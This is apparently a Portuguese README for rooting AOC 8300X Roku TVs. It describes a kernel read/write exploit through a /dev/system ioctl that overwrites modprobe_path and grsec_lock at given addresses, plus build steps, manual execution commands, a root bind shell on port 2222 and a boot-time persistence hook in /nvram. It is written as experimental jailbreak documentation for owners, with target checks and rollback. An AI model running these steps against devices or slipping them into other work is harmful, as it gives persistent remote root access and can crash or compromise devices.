# AOC 8300X (8308X / 8309X) — root manual e persistente (kernel 3.10.108)

> **Status no Miragem: EXPERIMENTAL / NÃO OFICIAL / NÃO VALIDADO EM HARDWARE PELA EQUIPE MIRAGEM.**
> Metadados em `aoc_targets.json` (`exploit_method: "dev-system-spi"`, oculto,
> fora do catálogo normal/`kernels.json`); **não é GhostLock** e nunca deve
> chamar `gx_bind_soft`. As afirmações de "validado" abaixo são do remetente
> (patch v2 de 2026-12-29); faltam logs/evidências independentes, confirmação de
> `SYS_IOCTL_MAGIC == 'S'`, formato real do `pcedit` e
> `System.map`/vmlinux dos builds. A integração no Miragem é **manual/teste**:
> o app/instalador só entrega `u501sh` no fallback + assets em
> `pkg:/data/aoc8300x/` (fontes, scripts, metadados e binários ARM compilados
> pelo build do repo); a persistência abaixo é standalone, não o `root_persist` V2.
> Detalhes: [`docs/AOC-8300X-3.10.108.md`](../../docs/AOC-8300X-3.10.108.md).

Alvos cobertos pelo patch (relato do remetente):
- **AOC 8309X / 43S5195** — OS 15.3.4.2402, build `AGG.34E02402A`
  (`AGG.34E02402A_@20260822_19:00`), kernel `3.10.108-grsec-rt122` build
  `Thu Jun 25 21:06:41 UTC 2026`;
- **AOC 8308X / 32S5195** — OS 16.0.4.853, build `AGH.04E00853A`
  (`AGH.04E00853A_@20261028_01:54`), kernel `3.10.108-grsec-rt122` build
  `Sun Oct 25 05:12:40 UTC 2026`.

Ambos ARMv7, sem KASLR. Este caminho **não usa GhostLock** (o 3.10.108 já tem o
fix do caminho futex/`rt_mutex`). Ele usa o ioctl **`IOCTL_SYS_SPI_LOAD` do
`/dev/system`** para leitura/escrita arbitrária do kernel e chega a root via
`modprobe_path`.

> Só para a sua TV (própria). Offset errado em outro kernel/build = panic.
> Nada é gravado em MTD/flash; só RAM do kernel e o hook em `/nvram`.

## Gating de alvo (fail-closed)

Nenhum binário usa offset fixo sem antes casar **build + kernel + modelo**
(`aoc_target.h`, espelhado em `targets/*.env`/`targets/*.json`):

- `/etc/build-info` deve começar por `AGG.34E02402A` (8309X) ou
  `AGH.04E00853A` (8308X);
- `/proc/version` deve conter `3.10.108-grsec-rt122` **e** a data de build do
  kernel do alvo;
- `pcedit -q rokumodel odmmodel` (funciona como uid 501 e root) deve retornar
  o par exato `8309X`/`43S5195` ou `8308X`/`32S5195` (equivale a
  model-number/model-name do ECP).

Qualquer divergência/arquivo ausente → `TARGET FAIL` e **retorna sem ioctl de
escrita** (`aocroot`, `sysr`, `sysw`, `zero_grsec`) ou aborta/restaura o hook
(`boot.sh`, `x.sh`). Para adicionar outro alvo, atualize `aoc_target.h` e os
arquivos em `targets/`.

## Arquivos e papel de cada um

| Arquivo | Papel |
|---|---|
| `aoc_target.h` | Tabela de alvos validados + detecção/gate (`/etc/build-info`, `/proc/version`, `pcedit`). |
| `targets/*.env`, `targets/*.json` | Metadata dos alvos (`aoc8309x-15.3.4.2402`, `aoc8308x-16.0.4.853`): modelo, build, kernel, offsets. |
| `aoc_poc.h` | Struct `aoc_io_sys_spi_t`, `AOC_IOCTL_SPI_LOAD` (`_IOWR('S',0x70,int)`) e helpers `aoc_kread`/`aoc_kwrite`; trata retorno do ioctl (`rc==0`). |
| `aocroot.c` | **Exploit principal** (uid 501): valida alvo/pré-requisitos, lê `modprobe_path`/`grsec_lock` e sanity-check, zera `grsec_lock` (`0xc043d240`), grava `/tmp/x\0` em `modprobe_path` (`0xc03f7f3c`) com **readback** e restauração em falha, executa `/tmp/appx/trig`. |
| `sysr.c` | Prova isolada de leitura (com gate): lê `modprobe_path` e mostra `ioctl rc/errno`. |
| `sysw.c` | Prova isolada de escrita (com gate): troca `modprobe_path` por `/tmp/x\0` e confere readback. |
| `zero_grsec.c` | Prova isolada (com gate): zera `grsec_lock` e confere readback. |
| `boot.sh` | **Persistência**: vira `/nvram/miragem/rootpersist/boot.sh`; chamado pelo hook `/nvram/SharedObjectNumPages` como `su app`. Valida alvo **antes de tudo**, faz backup do hook original, destaca worker, espera settle/`/dev/system`, copia `appx/` e roda `aocroot`. Em alvo desconhecido/divergente restaura o backup do hook e sai sem tocar no kernel. |
| `x.sh` | Vira `/tmp/x` (root script). Valida alvo, faz backup do hook original uma vez, recria o hook (atômico) e sobe `rootagent_clean` (`ra6 bindsh 2222`). |
| `u501_put.py` / `u501_exec.py` | Cliente host para o shell uid 501 (`u501sh` TCP 2223): enviar arquivo / executar comando. |

Os demais arquivos do bundle de boot (`rootagent_clean`, `after_root.sh`,
`miragemd`, `sroot_tool`, `ssh_*`, etc.) são os do app/bundle Miragem e ficam
em `/tmp/appx` (ou `/nvram/miragem/rootpersist/appx`).

## Compilar (host, ARMv7 estático)

```sh
# qualquer toolchain armv7 static/musl (ex.: /opt/x-tools/arm-linux-musleabihf-cross)
CC=arm-linux-musleabihf-gcc
$CC -O2 -static -no-pie -o aocroot aocroot.c
$CC -O2 -static -no-pie -o sysr sysr.c
$CC -O2 -static -no-pie -o sysw sysw.c
$CC -O2 -static -no-pie -o zero_grsec zero_grsec.c
printf '\377\377\377\377' > trig   # arquivo binário desconhecido p/ request_module
chmod 755 aocroot sysr sysw zero_grsec trig boot.sh x.sh
```

No repo Miragem, `python3 tools/build_parsejson_app.py` (sem `--no-compile`)
compila esses quatro binários com o toolchain `ARMEL_ROOT` já usado pelos
outros binários do app e empacota fontes, scripts, metadados e binários em
`apps/miragem-roku/data/aoc8300x/` / ZIP `data/aoc8300x/`. `--no-compile`
reaproveita os binários pré-compilados versionados nesse diretório (eles são
estáticos ARMv7; não foram executados em TV pela equipe Miragem). Também é
possível compilar localmente com `arm-linux-gnueabi-gcc-14` do `armel-root`
seguindo os mesmos flags do build do app (`-march=armv7-a -mfpu=vfpv3-d16 -O2
-static -no-pie`).

`./aocroot --check` (ou qualquer binário) mostra `TARGET ok ...` ou
`TARGET FAIL: ...` sem escrever no kernel.

## Execução manual (sem persistência ainda)

Pré-requisito: app Miragem no slot `dev` (ParseJSON UAF) com o patch de
descoberta da libc (`docs/AOC-8300X-3.10.108.md`), TV em dev mode. No app,
acionar o instalador **ParseJSON UAF**; como o kernel 3.10 não casa com
`kernels.json`, o app sobe o `u501sh` na porta **2223** (uid 501).

1. Enviar `aocroot`, `trig` e `x.sh` para a TV pelo `u501sh`:
   ```sh
   TV=192.168.1.100
   python3 u501_put.py $TV /tmp/appx/aocroot aocroot
   python3 u501_put.py $TV /tmp/appx/trig    trig
   python3 u501_put.py $TV /tmp/x            x.sh
   python3 u501_exec.py $TV 'chmod 755 /tmp/appx/aocroot /tmp/appx/trig /tmp/x; ls -l /tmp/appx/aocroot /tmp/appx/trig /tmp/x'
   ```
2. Conferir o gate e rodar o exploit:
   ```sh
   python3 u501_exec.py $TV '/tmp/appx/aocroot --check; /tmp/appx/aocroot; echo rc=$?'
   ```
   O que acontece:
   - `aocroot` valida build/kernel/modelo (falha → `TARGET FAIL`, rc=2, sem escrita);
   - zera `grsec_lock` e troca `modprobe_path` para `/tmp/x`, conferindo ioctl/readback;
   - executa `/tmp/appx/trig` → `request_module()` → kernel executa `/tmp/x`
     como **root**;
   - `/tmp/x` (a partir de `x.sh`) valida o alvo, faz backup do hook original
     e sobe `ra6 bindsh 2222`; o rootagent executa `/tmp/appx/after_root.sh`.
3. Conferir root:
   ```sh
   nc 192.168.1.100 2222       # ou ssh root@192.168.1.100 (porta 22)
   id                           # uid=0(root) gid=0(root)
   ```
   Ou do PC: `curl http://192.168.1.100:8090/api/status` → `{"root":true,...}`.
4. Opcional (provas isoladas): `sysr` lê `modprobe_path`, `sysw` grava
   `/tmp/x` com readback, `zero_grsec` zera lock com readback. Todas têm gate.

## Persistência pós-boot (hook `/nvram/SharedObjectNumPages`)

Com root ativo (SSH 22 ou shell 2222), instalar o bundle:

```sh
BASE=/nvram/miragem/rootpersist
mkdir -p $BASE/appx
cp -f /tmp/appx/* $BASE/appx/
cp -f /path/to/aocroot $BASE/appx/aocroot
cp -f /path/to/trig    $BASE/appx/trig
cp -f /path/to/boot.sh $BASE/boot.sh
cp -f /path/to/x.sh    $BASE/x.sh
chmod 755 $BASE/boot.sh $BASE/x.sh $BASE/appx/aocroot $BASE/appx/trig
```

O `x.sh` (root, na primeira execução) copia o conteúdo original de
`/nvram/SharedObjectNumPages` para `$BASE/SharedObjectNumPages.orig` (ou cria
`$BASE/SharedObjectNumPages.absent` se o arquivo não existia) e só então grava
o hook. Em instalação antiga em que o arquivo já é o hook e não há backup, o
script registra o aviso e não sobrescreve o backup; nesse caso guarde uma
cópia do conteúdo original antes de reinstalar. Para instalar manualmente em
um TV limpo, o hook é:

```sh
printf '%s\n' '; /bin/sh /nvram/miragem/rootpersist/boot.sh' > /nvram/SharedObjectNumPages
chmod 644 /nvram/SharedObjectNumPages
sync
```

O `boot.sh` valida alvo/modo antes de qualquer ação (e o worker revalida);
em build/kernel/modelo desconhecido restaura `SharedObjectNumPages.orig` (ou
remove o hook se `SharedObjectNumPages.absent`) e sai sem rodar `aocroot` —
evita bootloop após update de firmware. Em alvo válido ele aguarda ~20 s,
espera `/dev/system`, copia `appx/` para `/tmp/appx` e roda `aocroot`.
O `x.sh` recria esse hook a cada boot. Reboot é a validação: em ~30-40 s deve
haver `root:true` em `8090/api/status`, SSH 22 e shell 2222, sem abrir o app.

Rollback manual do hook:

```sh
BASE=/nvram/miragem/rootpersist
if [ -f "$BASE/SharedObjectNumPages.orig" ]; then
    cat "$BASE/SharedObjectNumPages.orig" > /nvram/SharedObjectNumPages
elif [ -f "$BASE/SharedObjectNumPages.absent" ]; then
    rm -f /nvram/SharedObjectNumPages
fi
sync
```

## Integração after_root / manager (2026-12-30)

- `after_root.sh` detecta AOC 8300X por `/etc/build-info`, `/etc/BUILD_PLID`
  (`AG`), `/proc/version` (kernel + data) e `pcedit -q rokumodel odmmodel`,
  confere os alvos de `aoc_targets.json` quando o arquivo está presente e
  grava `target.env`/`target.json` AOC em `/tmp/appx` e `/tmp/miragem`.
  Em AOC **nunca** executa `srpatch`/GhostLock/offsets H536X; com
  `grsec_lock=0` (já zerado pelo `aocroot`) zera apenas as tunables
  existentes em `/proc/sys/kernel/grsecurity` (tunable ausente como
  `chroot_deny_bad_rename` é ignorada; `sroot_tool` também trata `ENOENT`
  como `SKIP` não fatal).
- O app ParseJSON (fallback AOC) lê `pkg:/data/aoc8300x/aoc_targets.json`,
  instala `target.env`/`target.json` AOC e continua **manual** (não executa
  `aocroot` sozinho). `miragemd` detecta AOC ao vivo e reporta em
  `/api/status` e `/api/superroot`: `target` AOC, `exploit_method=dev-system-spi`,
  `supported/build_ok/kernel_ok/match` reais, `lock_addr=0xc043d240`;
  `ok` só é `true` com match/validação e ações GhostLock (`apply/*`) ficam
  bloqueadas em AOC. `method=dev-system-spi`/`ghostlock:false` também
  desabilitam os botões de superroot GhostLock no manager HTML/Studio.
- `APPS reapply` faz preflight de `patchtool`/`pluglist`: são helpers privados
  da Loja, não vão no ZIP/repo público e só são enviados por
  `tools/install_manager.sh` se existirem no diretório local privado. Sem eles
  o `after_root` registra `APPS reapply skip helpers ausentes` (não rc=1).
- Status do repositório continua **experimental/oculto**; os logs de hardware
  do proprietário (2026-12-30) validaram os dois builds/offsets/root, mas
  ainda faltam `System.map`/vmlinux dos kernels, reboot completo documentado
  e validação independente.

## Observações

- `modprobe_path`/`grsec_lock` são offsets desta build (`AGG.34E02402A`/`AGH.04E00853A`,
  3.10.108); o gate recusa qualquer outro build/kernel/modelo antes de escrever.
- `sysr`/`sysw`/`zero_grsec` são provas de bancada; o `aocroot` já faz o
  necessário para o root e também confere ioctl + readback.
- O firewall do Privacy depende de `xt_string`/ip6tables (ausentes neste
  kernel); hosts/DNS + LinkDB são a parte efetiva neste alvo.
